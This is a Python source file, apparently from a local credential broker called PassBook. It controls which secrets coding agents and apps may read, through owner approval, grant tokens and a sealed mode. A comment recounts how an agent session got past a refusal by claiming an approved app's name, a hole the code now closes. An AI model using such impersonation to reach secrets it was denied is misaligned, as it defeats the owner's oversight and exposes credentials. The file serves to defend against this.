    asking_project = str(payload.get("project") or "")
    wanted = [str(key).strip() for key in (payload.get("keys") or []) if str(key).strip()]

    connected = _managed_owned_names(asking_workspace, root)
    agent = _agent_of(payload)
    linked = _linked_once(caller, asking_workspace, root)
    own_work = _is_own_work(payload, caller)
    # A process this broker started is asking for what it was started with. Its
    # owner already answered for those keys when the command was allowed to run,
    # so it is not asked a second time for each one the command then reads.
    born = _placed(payload)
    born_with = set(born["keys"]) if born and (
        born.get("workspace") or passbook.ROOT_WORKSPACE_ID) == asking_workspace else set()
    allowed, refused, asked = [], [], []
    for key in wanted:
        verdict = access.decide_key(app, key, policy, root=root,
                                    workspace=asking_workspace, project=asking_project, agent=agent)
        if key in connected:
            verdict = _owner_only(verdict, app, key, root=root, workspace=asking_workspace, agent=agent, linked=linked)
        if verdict["outcome"] == "grant":
            allowed.append(key)
        elif verdict["outcome"] == "refuse":
            refused.append((key, verdict["why"]))
        elif key in born_with or own_work:
            allowed.append(key)
        else:
            asked.append(key)

    if asked:
        by = _spend_late_pass(app, agent, asked, asking_workspace, asking_project)
        if by:
            _record("approve", asked, app=app, granted=True,
                    reason=_late_words(by)[:200],
                    workspace=asking_workspace, root=root)
            allowed.extend(asked)
            asked = []
    chat = payload.get("chat") if isinstance(payload.get("chat"), Mapping) else None
    if asked and chat and (chat.get("ticket") or chat.get("session")):
        # The run after an Allow in Claude Code's own prompt (passbook_hook.py).
        said = _chat_answer(chat, app=app, asked=asked, workspace=asking_workspace,
                            project=asking_project, policy=policy, root=root)
        if said == "approve":
            allowed.extend(asked)
            asked = []
        elif said == "deny":
            refused.extend((key, "declined") for key in asked)
            asked = []
    if asked:
        # One prompt for the whole batch. Asking per key would train anyone into
        # approving without reading, which is worse than not asking at all.
        request_id, event = _queue(app, asked, reason, workspace=asking_workspace, project=asking_project,
                                   root=root, caller=caller, agent=agent, account=_account_of(payload),
                                   face=_face_of(payload))
        _record("ask", asked, app=app, granted=False, reason=reason or "waiting on approval",
                workspace=asking_workspace, root=root)
        decision = _await_decision(request_id, event)
        if decision == "approve":
            allowed.extend(asked)
        else:
            refused.extend((key, "declined" if decision == "deny" else "no answer in time")
                           for key in asked)

    # The last bound, and the only one about where the value GOES rather than
    # who may have it. A caller this broker started is answered from the key set
    # it was started with; anything else is offered the effect instead of the
    # value. Applied after the ask, so a person is never prompted to approve a
    # read that was going to be refused anyway.
    placed = _placed(payload)
    if allowed:
        try:
            import passbook_grant

            guarded_keys = set(passbook_grant.guarded(policy))
        except ImportError:
            guarded_keys = set()
        sealed = reads_mode(policy) == "sealed"
        # There used to be an exemption here: an app on the approved list could
        # still read plaintext while it was being migrated. It is gone, and it
        # had to go, because an app NAME is a claim. Anything could call itself
        # an approved one and read exactly what that app reads — which was
        # demonstrated from an agent session in six lines, asking as
        # `hivemindos` for a key the same agent had just been refused.
        #
        # An exemption that anything can claim is not a migration path, it is
        # the hole with a list attached. So sealed now means sealed, and the
        # only caller that receives a value is one this broker STARTED: the
        # grant token is minted here and cannot be guessed, which is the one
        # property a name never had. Everything that genuinely needs plaintext
        # — replication most of all — is wrapped in `passbook run` instead.
        keeping = []
        for key in allowed:
            if placed is not None:
                # A grant-backed caller gets exactly what its grant covers and
                # nothing more. Widening here would make the token a credential
                # of its own — steal it once, read the whole store forever.
                if (placed.get("workspace") or passbook.ROOT_WORKSPACE_ID) != asking_workspace:
                    refused.append((key, "the grant belongs to a different workspace"))
                elif key in placed["keys"]:
                    keeping.append(key)
                else:
                    refused.append((key, f"{key} is not part of the grant this process was started with"))
                continue
            if key in guarded_keys:
                # No exemption reaches a guard. That is what a guard is.
                refused.append((key, _use_refusal(key, guarded_key=True)))
                continue
            if sealed:
                refused.append((key, _use_refusal(key, guarded_key=False)))
                continue
            keeping.append(key)
        allowed = keeping

    if allowed:
        # Before reading: renew any sign-in among these keys that is about to
        # expire, so what the caller receives actually works.
        _refresh_if_needed(allowed, root, workspace=asking_workspace)
    granted = _resolve_values(allowed, workspace=asking_workspace, root=root, app=app,
                              owner_allowed=allowed)
    missing = [key for key in allowed if key not in granted]

    if allowed:
        _record("read", allowed, app=app, granted=not missing, reason=reason,
                workspace=asking_workspace, root=root)
    if refused:
        # A refusal is the interesting row: an app asked for something its policy
        # does not cover, which is either a policy to widen or a dependency doing
        # something nobody asked it to.
        _record("denied", [key for key, _ in refused], app=app, granted=False,
                reason="; ".join(sorted({why for _, why in refused}))[:200],
                workspace=asking_workspace, root=root)

    return {"ok": True, "granted": granted, "denied": sorted(key for key, _ in refused),
            "missing": sorted(missing), "workspace": asking_workspace,
            "why": {key: why for key, why in refused}}


# A short header on the existing socket, then the original signed UTF-8
# text or the JSON body of a regular proxy request. The sender waits for admission so even a service replaced between
# ping and connect cannot receive a partial oversized JSON line.
_UPLOAD_SLOTS = threading.BoundedSemaphore(3)
_CALL_LOCK = threading.Lock()
_CALLS = 0


@contextlib.contextmanager
def active_call():
    """Keep the app from switching services mid-call, including paired agents."""
    global _CALLS
    with _CALL_LOCK:
        _CALLS += 1
    try:
        yield
    finally:
        with _CALL_LOCK:
            _CALLS -= 1


def _active_calls() -> int:
    # A shared key's message is good only while this process runs, so one that is out holds a swap up too.
    agents = sys.modules.get("passbook_agents")
    out = agents.shares_waiting() if agents else 0
    with _CALL_LOCK, _OPERATION_LOCK:
        return _CALLS + len(_OPERATION_REVIEWS) + out


def _upload_size(payload: Mapping[str, Any]) -> int:
    if payload.get("op") != "managed" or not isinstance(payload.get("bodyJson"), str):
        return 0
    from passbook_managed_store import CONTROL_BYTES, UPLOAD_ACTIONS
    if payload.get("action") not in UPLOAD_ACTIONS:
        return 0
    size = len(payload["bodyJson"].encode())
    if size > CONTROL_BYTES or len(_line(payload)) > MAX_REQUEST_BYTES:
        return size
    return 0


def _line(payload: Mapping[str, Any]) -> bytes:
    return (json.dumps(payload, separators=(",", ":")) + "\n").encode()


def upload_preflight(payload: Mapping[str, Any], features: Mapping[str, Any]) -> dict[str, Any] | None:
    size = _upload_size(payload)
    if not size:
        return None
    from passbook_managed_store import SIGNED_BYTES, too_large
    if size > SIGNED_BYTES:
        return too_large(SIGNED_BYTES)
    available = features.get("managed_body_bytes")
    if features.get("managed_upload") != 1 or type(available) is not int or size > available:
        return _upload_unavailable()
    return None


def _upload_unavailable() -> dict[str, Any]:
    return {"ok": False, "code": "broker-update-required",
            "error": "The running PassBook service cannot accept this attachment. Open the latest "
                     "PassBook app to finish updating when idle. Nothing was sent to the provider."}


def _receive_upload(connection: socket.socket, header: dict[str, Any]) -> dict[str, Any]:
    from passbook_managed_store import OPERATION_BYTES, SIGNED_BYTES, UPLOAD_ACTIONS
    size = header.pop("bodyBytes", None)
    managed = header["op"] == "managed-upload"
    limit = SIGNED_BYTES if managed else OPERATION_BYTES
    if type(size) is not int or not 0 < size <= limit or "bodyJson" in header or "body" in header:
        raise ValueError("invalid upload header")
    if managed and (header.get("action") not in UPLOAD_ACTIONS
                    or not isinstance(header.get("signature"), str) or not header["signature"]):
        raise ValueError("invalid managed operation")
    connection.sendall(b"+")
    deadline = time.monotonic() + 15
    data = bytearray()
    while len(data) < size:
        left = deadline - time.monotonic()
        if left <= 0:
            raise TimeoutError()
        connection.settimeout(left)
        chunk = connection.recv(min(65536, size - len(data)))
        if not chunk:
            raise ValueError("incomplete upload")
        data.extend(chunk)
    connection.settimeout(CONNECT_TIMEOUT)
    if managed:
        return {**header, "op": "managed", "bodyJson": data.decode("utf-8")}
    # Only the body comes from the upload. The normal proxy path still
    # identifies the caller and enforces workspace and destination policy.
    return {**header, "op": "proxy", "body": json.loads(data.decode("utf-8"))}


def _serve_one(connection: socket.socket, root: Path | None) -> None:
    with contextlib.ExitStack() as resources:
        try:
            _serve_request(connection, root, resources)
        finally:
            with contextlib.suppress(OSError):
                connection.close()


def _serve_request(connection: socket.socket, root: Path | None, resources: contextlib.ExitStack) -> None:
    try:
        connection.settimeout(CONNECT_TIMEOUT)
        chunks, total = [], 0
        while True:
            chunk = connection.recv(4096)
            if not chunk:
                break
            total += len(chunk)
            if total > MAX_REQUEST_BYTES:
                connection.sendall(b'{"ok":false,"code":"request-too-large","error":"request too large"}\n')
                return
            chunks.append(chunk)
            if b"\n" in chunk:
                break
        raw = b"".join(chunks).decode("utf-8").strip()
        if not raw:
            return
        payload = json.loads(raw)
        if payload.get("op") not in {"ping", "status", "pending", "grants", "vault"}:
            resources.enter_context(active_call())
        if payload.get("op") in ("managed-upload", "proxy-upload"):
            if not _UPLOAD_SLOTS.acquire(timeout=5):
                connection.sendall(b"-")
                return
            resources.callback(_UPLOAD_SLOTS.release)
            payload = _receive_upload(connection, payload)
        caller = _caller(connection)
        # Before anything reads who is asking: the agent is the one the system vouches for.
        payload = _with_true_agent(payload, caller)
        if str(payload.get("op") or "") == "spawn" and payload.get("stream"):
            # Answers in frames rather than one object, and for as long as the
            # child runs. It writes to the connection itself and there is
            # nothing left to send afterwards.
            _spawn_streaming(payload, root, caller, connection)
            return
        answer = _handle(payload, root, caller)
    except (OSError, ValueError, UnicodeDecodeError):
        answer = {"ok": False, "error": "bad request"}
    except Exception as error:  # noqa: BLE001 — see below
        # Any unhandled failure in here used to end the thread without replying,
        # and the client then sat out its entire timeout — two minutes of
        # nothing, for a malformed policy file. Answering with the failure lets
        # the client fall back to the stores immediately, which is the same
        # thing it does when no broker is running at all.
        answer = {"ok": False, "error": f"broker failed to answer: {type(error).__name__}"}
    try:
        connection.sendall(_line(answer))
    except OSError:
        pass


_STOPPING = threading.Event()


def _stop_on_sigterm() -> None:
    """Turn SIGTERM into an ordinary exit from the serve loop.

    `passbook broker stop` sends SIGTERM, and Python's default handler ends the
    interpreter where it stands — no `finally`, so the data key is never zeroed
    on the way out and the socket is left for `stop()` to sweep up afterwards.
    Handling it instead means every shutdown leaves through the same door.

    A handler can only be installed from the main thread; served from a thread
    (a test, an embedder) this quietly leaves the default in place, which is the
    behaviour everything had before.
    """
    _STOPPING.clear()

    def _handler(_signum, _frame):
        # Raising is what makes it prompt. A handler that only sets a flag
        # returns into the blocked `accept()`, which Python then retries for the
        # rest of its timeout (PEP 475) — so `stop()` would wait out a full tick
        # every time. The flag is set as well because the loop condition reads
        # it, and the raise lands in the `except KeyboardInterrupt` that a
        # foreground Ctrl-C already used.
        _STOPPING.set()
        raise KeyboardInterrupt

    try:
        import signal

        signal.signal(signal.SIGTERM, _handler)
    except (AttributeError, OSError, ValueError):
        pass


def _drop_pid_file_if_ours(root: Path | None) -> None:
    """Remove the pid file only while it still names this process."""
    try:
        if int(pid_path(root).read_text(encoding="utf-8").strip()) == os.getpid():
            pid_path(root).unlink(missing_ok=True)
    except (OSError, ValueError):
        pass


def serve(*, root: Path | None = None, ready: threading.Event | None = None,
          open_with_device: bool = False) -> None:
    """Run the broker in the foreground until interrupted.

    `open_with_device` is the whole of "stay open between reboots", and it is a
    flag rather than a behaviour because of what it means: the vault opens with
    nobody present, using key material the OS keystore hands to anything running
    as this user. Off, a reboot leaves the store shut until a person signs in —
    which is the honest default and, on the machine this was written, was
    already what happened. Nothing auto-opened; a device factor only made the
    manual sign-in passwordless, which is a different and much smaller thing
    than it sounded like.
    """
    store_root(root).mkdir(parents=True, exist_ok=True)
    if running(root=root):
        raise RuntimeError(f"A broker is already listening on {endpoint(root)}")

    # Before the socket exists, and before any key is ever opened here. This
    # process is about to hold the data key in memory, and on a stock macOS
    # `lldb -p <pid>` would read it straight out — no exploit, no root, a tool
    # that ships with the OS. Refusing the attach is the wall beside the door
    # every other check in this file is guarding.
    global _HARDENED
    try:
        import passbook_harden

        _HARDENED = passbook_harden.deny_debugger()
    except ImportError:
        _HARDENED = {"ok": False, "how": "not installed",
                     "why": "process hardening is not installed on this machine"}

    # In this process the rules in force are the ones held here, not the file (passbook_rules.py).
    access.ENFORCER = _enforced_policy
    try:
        # For this machine's collector: keys here travel sealed to paired machines only (passbook_sync).
        import passbook_sync

        passbook_sync.mark_paired_only(store_root(root))
    except Exception:  # noqa: BLE001 — the door opens whether or not the note was written
        pass
    server = _listen(root)

    pid_path(root).write_text(str(os.getpid()), encoding="utf-8")
    if not _WINDOWS:
        # Windows has no mode bits to set here; the file sits inside a profile
        # directory the account already owns.
        os.chmod(pid_path(root), 0o600)

    # From here on, reads inside THIS process can open a sealed store once
    # somebody signs in. No other process installs this, which is what makes
    # the broker the only door rather than merely the polite one.
    passbook.set_unsealer(_unsealer)

    if open_with_device:
        # Deliberately after the socket exists and before `ready`, so a caller
        # that waits for readiness gets a broker that is already open rather
        # than one that opens a moment later — a race that would look like
        # intermittently missing credentials at boot.
        opened = signin(device=True, root=root)
        if opened.get("ok"):
            _record("signin", ["*"], app="passbook-broker", granted=True,
                    reason="opened at start with this machine's device factor")
        else:
            # Not fatal. A broker that refuses to start because it could not
            # open the vault takes the machine down over a factor somebody may
            # have removed on purpose; one that starts shut behaves exactly as
            # it does on every other boot.
            print(f"could not open the vault with the device factor: "
                  f"{opened.get('error', 'no reason given')}", file=sys.stderr)

    if ready is not None:
        ready.set()

    threading.Thread(target=_keep_web_links_current, args=(root,), daemon=True).start()
    threading.Thread(target=_keep_balances_watched, args=(root,), daemon=True).start()
    threading.Thread(target=_live_sync, args=(root,), daemon=True, name="passbook-live").start()
    threading.Thread(target=_answer_paired_agents, args=(root,), daemon=True, name="passbook-agents").start()

    # A throwaway store — a test tree, a `mktemp -d` HIVE_HOME, a container
    # layer — is deleted far more often than it is shut down. Without this the
    # broker outlives it: listening on a socket whose directory is gone, so no
    # client can ever reach it again, and still holding a data key in memory for
    # a store that no longer exists. It has to notice that itself, because the
    # thing that would have stopped it is the thing that went away.
    #
    # `bound` is None where the listener cannot answer — the Windows pipe, whose
    # namespace is not a directory and cannot go missing this way. There the
    # check is skipped rather than guessed at.
    bound = server.identity()
    if bound is not None:
        server.settimeout(STORE_CHECK_SECONDS)

    def still_ours() -> bool:
        return bound is None or server.identity() == bound

    ours = True
    try:
        _stop_on_sigterm()
        while not _STOPPING.is_set():
            try:
                connection = server.accept()
            # `socket.timeout`, not `TimeoutError`: the two are the same class
            # from 3.10 on but not on 3.9, which this still supports, and there
            # the wrong name falls through to the `OSError` arm below and stops
            # the broker on its first idle tick.
            except socket.timeout:
                # Nothing came in; spend the pause checking we are still findable.
                if not still_ours():
                    ours = False
                    break
                continue
            except OSError:
                break
            stale = not still_ours()
            if stale or _STOPPING.is_set():
                # The last connection this socket will ever take. `ours` turns
                # only on staleness: a plain stop still owns its own files.
                ours = not stale
                try:
                    connection.close()
                except OSError:
                    pass
                break
            threading.Thread(target=_serve_one, args=(connection, root), daemon=True).start()
    except KeyboardInterrupt:
        pass
    finally:
        # Whatever ends us, the data key goes with us. It only ever lived here —
        # and so does everything we started, which is holding values opened with
        # it. Children first: once the key is gone they could not be re-served
        # anyway, and leaving them would mean live credentials in a process the
        # operator believes they just locked.
        _end_live_children()
        with _VAULT_LOCK:
            _forget_dek()
        passbook.set_unsealer(None)
        server.close(unlink=ours)
        if ours:
            pid_path(root).unlink(missing_ok=True)
        else:
            # The name at our path now belongs to something else — a broker that
            # replaced us, most likely. Deleting its socket would be the last
            # thing we ever did, and it would take the live broker with us.
            _drop_pid_file_if_ours(root)


# ── talking to it ──────────────────────────────────────────────────────────


@contextlib.contextmanager
def _dial(root: Path | None, timeout: float):
    """A connection to the broker, however this platform reaches one.

    Raises `FileNotFoundError` when nothing is listening, which `_ask` turns
    into None — "there is no broker", which is a different answer from "the
    broker said no" and must not be confused with it.
    """
    if _WINDOWS:
        name = passbook_pipe.pipe_name(store_root(root))
        if not passbook_pipe.is_listening(name):
            raise FileNotFoundError(name)
        client = passbook_pipe.connect(name, timeout)
        try:
            yield client
        finally:
            client.close()
        return

    path = socket_path(root)
    if not path.exists():
        raise FileNotFoundError(str(path))
    with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as client:
        client.settimeout(timeout)
        with _bindable(path) as name:
            client.connect(name)
        yield client


def _not_our_service(client: Any, payload: Mapping[str, Any], root: Path | None) -> dict[str, Any] | None:
    """A refusal, when this is the app's own copy, `payload` carries a secret, and the process holding the socket is
    not the service the app runs (passbook_service.py). None when the request may go.

    Asked before a byte is sent: the password is the thing a process listening in the service's place is after.
    """
    if _WINDOWS:
        return None  # The pipe is refused unless its server runs as you (passbook_pipe); nothing more yet.
    try:
        import passbook_lineage
        import passbook_service
    except ImportError:
        return None
    if not passbook_service.carries_secret(payload):
        return None
    runtime = passbook_service.own_runtime()
    if runtime is None:
        return None
    why = passbook_service.check(passbook_lineage.peer_pid(client), store=store_root(root), runtime=runtime)
    if not why:
        return None
    return {"ok": False, "code": "service-unverified", "why": why,
            "error": f"{passbook_service.REFUSAL} ({why}.) Restart it from PassBook, then try again."}


def _ask(payload: Mapping[str, Any], *, root: Path | None = None, timeout: float | None = None,
         report_transport_error: bool = False):
    if timeout is None:
        timeout = REQUEST_TIMEOUT if payload.get("op") == "request" else CONNECT_TIMEOUT
    try:
        with _dial(root, timeout) as client:
            refused = _not_our_service(client, payload, root)
            if refused:
                return refused
            data = None
            if _upload_size(payload):
                header = dict(payload, op="managed-upload")
                data = header.pop("bodyJson").encode()
                frame = _line({**header, "bodyBytes": len(data)})
            else:
                frame = _line(payload)
                if len(frame) > MAX_REQUEST_BYTES and payload.get("op") == "proxy" and "body" in payload:
                    from passbook_managed_store import OPERATION_BYTES, too_large
                    header = dict(payload, op="proxy-upload")
                    data = json.dumps(header.pop("body"), ensure_ascii=False, separators=(",", ":")).encode()
                    if len(data) > OPERATION_BYTES:
                        return too_large()
                    frame = _line({**header, "bodyBytes": len(data)})
            if len(frame) > MAX_REQUEST_BYTES:
                from passbook_managed_store import too_large
                return too_large(MAX_REQUEST_BYTES)
            client.sendall(frame)
            if data is not None:
                ready = client.recv(1)
                if ready == b"-":
                    return {"ok": False, "code": "upload-busy",
                            "error": "PassBook is busy with other uploads. Nothing was sent to the provider."}
                if ready != b"+":
                    return _upload_unavailable()
                client.sendall(data)
            chunks = []
            while True:
                chunk = client.recv(4096)
                if not chunk:
                    break
                chunks.append(chunk)
                if b"\n" in chunk:
                    break
        return json.loads(b"".join(chunks).decode("utf-8").strip())
    except PermissionError:
        if report_transport_error:
            return {"ok": False, "status": "unavailable", "running": None, "unlocked": None,
                    "error": "This app cannot access PassBook. Check its permissions and try again."}
        return None
    except (FileNotFoundError, ConnectionRefusedError):
        return None
    except (OSError, ValueError) as error:
        if report_transport_error:
            detail = ("PassBook didn't respond in time." if isinstance(error, TimeoutError)
                      else "PassBook couldn't confirm the result.")
            return {"ok": False, "status": "unavailable", "running": None, "unlocked": None,
                    "error": detail + " Check your sign-in status in PassBook before trying again."}
        return None


def offers_capture(*, root: Path | None = None) -> bool:
    """Does the broker that is running know what a capture request is?

    Asked before sending one, because the answer cannot be learned afterwards:
    a broker from before capture ignores the field and starts the child with
    real values.
    """
    answer = _ask({"op": "ping"}, root=root, timeout=1.0)
    return bool(answer and answer.get("ok") and answer.get("capture"))


# ── a run inside Claude Code says which chat it is in ─────────────────────
#
# PassBook's hook (passbook_hook.py) shows Claude Code's own permission prompt
# and leaves a prompt ticket with the broker, held for that chat (its session id)
# and that command. When the person allows it, Claude Code runs the command and
# `run` says which chat it runs in; the broker spends the ticket that matches.
# Nothing is added to the command, so the prompt shows the agent's command as
# written. (1.10.44 to 1.10.46 exported the ticket in it: "very ugly", and the
# ticket was on screen.)

CLAUDE_SESSION_ENV = "CLAUDE_CODE_SESSION_ID"
_CARRIED: dict[str, str] = {}


def command_sha(argv: Sequence[str]) -> str:
    """What a prompt ticket is bound to: the exact argument list it showed."""
    import hashlib
    return hashlib.sha256(json.dumps([str(part) for part in argv]).encode("utf-8")).hexdigest()


def carry_chat_ticket(command: Sequence[str]) -> bool:
    """Remember, for this run, which Claude Code chat it runs in and what it runs."""
    session = os.environ.get(CLAUDE_SESSION_ENV, "").strip()
    _CARRIED.clear()
    if session and _TOOL_USE_ID.match(session):
        _CARRIED.update(session=session, command_sha=command_sha(command))
    return bool(_CARRIED)


def _carried_chat() -> dict[str, str] | None:
    """What this run says about its chat, once. A second call gets nothing."""
    if not _CARRIED.get("session"):
        return None
    said = {"session": _CARRIED["session"], "answer": "approve", "remember": "",
            "command_sha": _CARRIED.get("command_sha", "")}
    _CARRIED.clear()
    return said


def chat_offer(keys: Iterable[str], *, app: str, reason: str = "", project: str = "",
               agent: str = "", command: Sequence[str] | None = None,
               environ: Mapping[str, str] | None = None,
               transcript: str = "", tool_use_id: str = "", session: str = "", question: bool = False,
               prompt: bool = True, mcp: bool = False, command_hash: str = "",
               root: Path | None = None, timeout: float = 4.0) -> dict[str, Any] | None:
    """The hook's question: would these keys wait on the owner, and may the chat answer?

    None when there is no broker, or one too old to know the question.
    """
    payload: dict[str, Any] = {
        "op": "chat_offer", "app": app, "keys": list(keys), "reason": reason,
        "project": project, "workspace": _here(root), "agent": agent,
        "command_sha": command_hash or (command_sha(command) if command else ""),
        # An MCP call: the answer is spent by that chat's MCP server, found by the processes above this hook.
        "mcp": bool(mcp),
        "transcript": transcript, "tool_use_id": tool_use_id, "session": session,
        "question": bool(question),
        # False where Claude Code will not show its permission prompt (bypassPermissions): the question card
        # or PassBook's window, never a prompt ticket nobody can see.
        "no_prompt": not prompt,
    }
    if agent:
        payload.update(account=access.agent_account(environ), picture=access.agent_picture(environ),
                       agent_kind=access.agent_kind(environ))
    answer = _ask(payload, root=root, timeout=timeout)
    if not isinstance(answer, dict) or not answer.get("ok"):
        return None
    return answer


def spawn_streaming(command: Sequence[str], keys: Iterable[str], *, app: str,
                    cwd: str = "", reason: str = "", project: str = "", workspace: str = "",
                    out=None, err=None, root: Path | None = None,
                    capture: Mapping[str, Any] | None = None, named: bool = True) -> dict[str, Any] | None:
    """Have the broker run a command, writing its scrubbed output here as it comes.

    `named=False` says the caller named no keys and `keys` is the whole store: what would need an answer is
    left out rather than asked about (`_decide_many`).

    The client end of `_spawn_streaming`. Returns the final frame, or None when
    there is no broker to ask — None meaning "not available", never "refused",
    because a caller that conflated those would fall back to running the command
    with no credentials and report a policy decision as a missing key.
    """
    out = sys.stdout if out is None else out
    err = sys.stderr if err is None else err
    payload = {
        "op": "spawn", "stream": True, "app": app, "command": list(command),
        "keys": list(keys), "reason": reason, "project": project,
        "workspace": workspace or _here(root),
        # The child belongs where the caller is standing, not where the daemon
        # was started. Without these it runs in the broker's cwd with the
        # broker's PATH, which breaks every relative path and every tool
        # installed since the daemon came up.
        "cwd": cwd or os.getcwd(),
        "env": {name: value for name, value in os.environ.items()
                if value and name != "PASSBOOK_GRANT"},
        "agent": _agent_here(),
        "account": access.agent_account() if _agent_here() else "",
        "picture": access.agent_picture() if _agent_here() else "",
        "agent_kind": access.agent_kind() if _agent_here() else "",
    }
    if capture is not None:
        payload["capture"] = dict(capture)
    if not named:
        payload["named"] = False
    carried = _carried_chat()
    if carried:
        payload["chat"] = carried
    try:
        # No overall deadline: the child decides how long this takes, and a
        # timeout here would kill a legitimate build at an arbitrary minute.
        with _dial(root, None) as client:
            client.sendall((json.dumps(payload, separators=(",", ":")) + "\n").encode("utf-8"))
            final: dict[str, Any] = {}
            buffer = b""
            done = False
            while not done:
                chunk = client.recv(65536)
                if not chunk:
                    break
                buffer += chunk
                while b"\n" in buffer:
                    line, buffer = buffer.split(b"\n", 1)
                    if not line.strip():
                        continue
                    frame = json.loads(line.decode("utf-8"))
                    kind = frame.get("t")
                    if kind == "out":
                        out.write(frame.get("d", ""))
                        out.flush()
                    elif kind == "err":
                        err.write(frame.get("d", ""))
                        err.flush()
                    elif kind == "begin":
                        final["begin"] = frame
                    elif kind == "end":
                        # The end frame IS the answer, not a hint that one is
                        # coming. Reading on until the socket closes instead —
                        # which the first version did — hangs for as long as the
                        # server takes to get round to closing it, and every run
                        # sat there having already printed everything it had.
                        final.update(frame)
                        done = True
            return final or None
    except (OSError, ValueError, UnicodeDecodeError):
        return None


def running(*, root: Path | None = None) -> bool:
    answer = _ask({"op": "ping"}, root=root, timeout=1.0)
    return bool(answer and answer.get("ok"))


_SAID = threading.local()


@contextlib.contextmanager
def as_agent(name: str):
    """For a caller that knows which agent it is serving and is not running inside it:
    the MCP server is started by the chat program, and nothing in its environment says so."""
    before = getattr(_SAID, "agent", None)
    _SAID.agent = access.agent_name(name)
    try:
        yield
    finally:
        _SAID.agent = before


def _agent_here() -> str:
    said = getattr(_SAID, "agent", None)
    return said if said is not None else access.agent_runtime()


def request_through_broker(
    keys: Iterable[str],
    *,
    app: str,
    reason: str = "",
    workspace_id: str = "",
    root: Path | None = None,
) -> dict[str, str] | None:
    """Ask the broker. Returns None when there is no broker to ask.

    None means "not available", never "denied" — those are different answers and
    a caller that conflated them would fail open on a refusal.
    """
    # The project is worked out here rather than asked for, so every caller
    # that already reaches the broker is held to it without changing its code.
    try:
        import passbook

        here = passbook.project()
    except Exception:  # noqa: BLE001 — no project is the common case
        here = ""
    requested = list(keys)
    answer = _ask({
        "op": "request", "app": app, "keys": requested,
        "reason": reason, "workspace": workspace_id or _here(root), "project": here,
        # Proof of birth, not of identity: a process the broker spawned carries
        # the token it was spawned with, and gets answered from that grant's key
        # set. Everything else is an unplaced caller and, in sealed mode, is
        # offered `spawn` rather than a value.
        "grant": os.environ.get("PASSBOOK_GRANT", ""),
        # Whether a coding agent is behind this, so the `agents` rule can apply to it.
        "agent": _agent_here(),
        "account": access.agent_account() if _agent_here() else "",
        "picture": access.agent_picture() if _agent_here() else "",
        "agent_kind": access.agent_kind() if _agent_here() else "",
        # The run after an Allow in Claude Code's prompt carries its ticket here, once.
        **({"chat": carried} if (carried := _carried_chat()) else {}),
        # As long as a person has to answer, and a little more. The fixed two minutes
        # gave up before a phone's three were over, and that read as "no broker".
    }, root=root, timeout=max(REQUEST_TIMEOUT, _approval_timeout() + 15.0))
    if not answer or not answer.get("ok"):
        return None
    if answer.get("code") == "managed-connection-required":
        _OWNER_SAID.update(dict.fromkeys(requested, "managed-connection-required"))
    why = answer.get("why")
    if isinstance(why, dict):
        for key, said in why.items():
            # An inherited key can be the only managed key in a mixed reply.
            if said == _MANAGED_OWNER_REFUSAL:
                _OWNER_SAID[str(key)] = "managed-connection-required"
            elif said in ("declined", "no answer in time"):
                _OWNER_SAID[str(key)] = said
    granted = answer.get("granted")
    return granted if isinstance(granted, dict) else {}


# What the owner answered for the keys this process asked for and did not get.
# `request_through_broker` hands back values and nothing else, so a key its owner
# declined came back exactly like one in a locked vault, and the caller said
# "encrypted; sign in" to somebody who had just said no.
_OWNER_SAID: dict[str, str] = {}


def owner_said(keys: Iterable[str] = ()) -> dict[str, str]:
    """Why a requested key was declined, is pending, or requires a verified connection."""
    wanted = set(keys)
    return {key: said for key, said in _OWNER_SAID.items() if not wanted or key in wanted}


def forget_owner_said() -> None:
    _OWNER_SAID.clear()


def seal_values(values: Mapping[str, str], *, app: str = "passbook",
                workspace_id: str = "", root: Path | None = None) -> dict[str, Any]:
    """Write values into the store sealed, using the key the broker holds.

    Returns `{"ok": False, ...}` when there is no broker or the vault is shut,
    and a caller must treat that as "could not seal" rather than "did not need
    to" — writing the plaintext instead is exactly the bug this exists to stop.
    """
    answer = _ask({"op": "seal_values", "app": app, "workspace": workspace_id or _here(root),
                   "values": dict(values)}, root=root, timeout=30.0)
    if answer is None:
        return {"ok": False, "error": "no broker is running, so nothing could be sealed"}
    return answer


def confirm_change(kind: str, keys: Iterable[str], *, app: str, reason: str = "",
                   workspace: str = "", root: Path | None = None) -> dict[str, Any]:
    """Ask the person to approve a change. Returns the decision, or None-ish.

    A broker that is not running means confirmation cannot be obtained. That is
    reported as `unavailable` rather than as approval: a toggle whose enforcement
    disappears when a daemon stops is not a toggle, it is a suggestion.
    """
    answer = _ask({
        "op": "confirm", "kind": kind, "app": app,
        "keys": [str(k) for k in keys], "reason": reason, "workspace": workspace or _here(root),
    }, root=root, timeout=_approval_timeout() + 5.0)
    if answer is None:
        return {"ok": False, "decision": "unavailable",
                "error": "No broker is running, so that change could not be confirmed."}
    return answer


def signin(
    *,
    profile: str = "",
    password: str = "",
    recovery: str = "",
    credential_id: str = "",
    prf_secret: bytes = b"",
    device: bool = False,
    device_factor: str = "",
    device_key: str = "",
    duration: str = "",
    workspace: str = "",
    app: str = "passbook",
    root: Path | None = None,
) -> dict[str, Any]:
    """Open the vault in the broker. The data key never comes back over the wire.

    The factor crosses one 0600 socket and is turned into a key on the far side;
    what returns is a yes or a no. A caller therefore cannot cache the key, leak
    it, or pass it on, because it never had it.
    """
    payload: dict[str, Any] = {"op": "signin", "profile": profile, "app": app,
                               "workspace": workspace or _here(root)}
    if workspace:
        payload["workspace"] = workspace
    if duration:
        payload["duration"] = duration
    if password:
        payload["password"] = password
    elif recovery:
        payload["recovery"] = recovery
    elif prf_secret:
        payload["prf_secret"] = base64.urlsafe_b64encode(prf_secret).decode("ascii").rstrip("=")
        payload["credential_id"] = credential_id
    elif device:
        payload["device"] = True
        if device_factor:
            payload["device_factor"] = device_factor
        if device_key:
            payload["device_key"] = device_key
    answer = _ask(payload, root=root, timeout=30.0, report_transport_error=True)
    if answer is None:
        return {"ok": False, "error": "Couldn't reach PassBook. Open PassBook and try signing in again."}
    return answer


def signout(*, workspace: str = "", everything: bool = False,
            root: Path | None = None) -> dict[str, Any]:
    """Lock a workspace, or every one. The keys are dropped and overwritten."""
    payload: dict[str, Any] = {"op": "signout", "workspace": workspace or _here(root)}
    if everything:
        payload["all"] = True
    elif workspace:
        payload["workspace"] = workspace
    answer = _ask(payload, root=root)
    if answer is None:
        return {"ok": False, "error": "no broker is running"}
    return answer


def vault_status(*, root: Path | None = None, workspace: str = "") -> dict[str, Any]:
    """Locked or open, which profile, how long left, and what the store holds."""
